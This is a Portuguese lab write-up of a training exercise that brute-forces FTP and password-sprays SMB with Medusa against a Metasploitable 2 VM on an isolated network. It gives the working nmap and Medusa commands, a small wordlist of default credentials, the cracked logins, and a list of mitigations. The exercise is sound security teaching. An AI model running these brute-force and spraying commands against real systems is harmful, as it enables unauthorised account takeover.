# Simulando um Ataque de Brute Force com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da DIO em ambiente controlado (VirtualBox Host-Only).

## Ambiente Utilizado
- **VirtualBox:** Rede interna (Host-Only)
- **Atacante:** Kali Linux (Ferramentas: Nmap e Medusa)
- **Alvo:** Metasploitable 2 (IP: `192.168.56.101`)

## Wordlists Criadas
- `usuario.txt`: `msfadmin`, `admin`, `user`, `root`
- `senhas.txt`: `123456`, `password`, `msfadmin`, `admin`

## Testes Realizados

### 1. Reconhecimento com Nmap
```bash
nmap -sV 192.168.56.101
```

### 2. Força Bruta em FTP (Medusa)
```bash
medusa -h 192.168.56.101 -U usuario.txt -P senhas.txt -M ftp
```
Resultado: `ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`

![Evidência Nmap](images/Capturar.PNG)

### 3. Password Spraying em SMB (Medusa)
```bash
medusa -h 192.168.56.101 -U usuario.txt -p msfadmin -M smbnt
```
Resultado: `ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`

![Evidência FTP](images/smb.PNG)

![Evidência SMB](images/usuario.PNG)


## Medidas de Mitigação
- Política de senhas fortes e remoção de credenciais padrão.
- Autenticação Multifator (MFA).
- Bloqueio de conta / Rate Limiting (ex: `Fail2ban`) após tentativas falhas.
- Monitoramento de logs para identificar múltiplas tentativas de login.
-
